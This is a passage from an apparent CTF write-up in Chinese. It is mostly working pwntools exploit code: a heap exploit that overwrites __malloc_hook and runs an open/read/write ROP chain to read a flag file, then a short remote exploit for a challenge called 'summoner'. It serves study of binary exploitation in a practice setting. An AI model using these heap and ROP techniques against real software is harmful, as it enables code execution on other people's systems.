#-------------------------------------------
fd=heap_base+0x31C0
print("fd==>",fd)
fake_bk=heap_base+0x30-0x10-5
pal=0x300*b'a'+p64(0)+p64(0x101)+p64(fd)+p64(fake_bk)
rename(1,pal)
#debug()
#------------------------------------------
add(0,0x217,b'a')
delete(0)
#debug()
malloc_hook=main_arena_addr-0x10
rename(0,p64(malloc_hook))

add(0,0xf0,b'a')     ##要先放到tcache才能改tcache的数量，不然放不进去，然后再magic
debug()
magic(b'a')
debug()
magic(b'a')
debug()

magic_gadget = libc_base+0x000000000008cfd6
payload = p64(magic_gadget)
magic(payload) # __malloc_hook --> gadget(add rsp,0x48)

p_rdi = libc_base + 0x0000000000026542
p_rsi = libc_base + 0x0000000000026f9e
p_rdx = libc_base + 0x000000000012bda6
p_rax = libc_base + 0x0000000000047cf8
syscall = libc_base + 0x00000000000cf6c5
rop_heap = heap_base + 0x44b0 # './flag'

# bad syscall
# rops = p64(p_rdi)+p64(rop_heap) + p64(p_rsi)+p64(0)
# rops += p64(libc.sym['open']+libc_base)
# rops += p64(p_rdi)+p64(3)+p64(p_rsi)+p64(heap_base+0x260)+p64(p_rdx)+p64(0x70)
# rops += p64(libc.sym['read']+libc_base)
# rops += p64(p_rdi)+p64(1)+p64(p_rsi)+p64(heap_base+0x260)+p64(p_rdx)+p64(0x70)
# rops += p64(libc.sym['write']+libc_base)

rops = p64(p_rdi)+p64(rop_heap)
rops += p64(p_rsi)+p64(0)
rops += p64(p_rdx)+p64(0)
rops += p64(p_rax)+p64(2)
rops += p64(syscall)
#rops += p64(libc.sym['open'])
#read
rops += p64(p_rdi)+p64(3)
rops += p64(p_rsi)+p64(heap_base+0x260)
rops += p64(p_rdx)+p64(0x70)
rops += p64(p_rax)+p64(0)
rops += p64(syscall)
#rops += p64(libc.sym['read'])
#write
rops += p64(p_rdi)+p64(1)
rops += p64(p_rsi)+p64(heap_base+0x260)
rops += p64(p_rdx)+p64(0x70)
rops += p64(p_rax)+p64(1)
rops += p64(syscall)

# dbs("b *__malloc_hook")
sla(b'> ',b'1')
sla(b'idx: ',b'0')
sla(b'hero name: ',rops)
sh.interactive()

sh.interactive()
```

## metasequoia_2020_summoner

本题其实只是一个纸老虎

![image-20240311224248322](./images/14.webp)

这便是题目的大意

但是他在free的时候free的其实是存储name的堆块，因此就很好构造

```python
from pwn import *

sh = remote('node5.buuoj.cn', 29952)

def cmd(s):
	sh.recvuntil('> ')
	sh.sendline(s)

def summon(name):
	sh.sendlineafter('> ', b'summon ' + name)
	sh.recvuntil('\n')

def release():
	sh.sendlineafter('> ', b'release')
	sh.recvuntil('Released.\n')

def strike():
	sh.sendlineafter('> ', b'strike')

fake=b'a'*8+p64(5)

summon(fake)
release()
summon(b'aaaa')
strike()

sh.interactive()
```
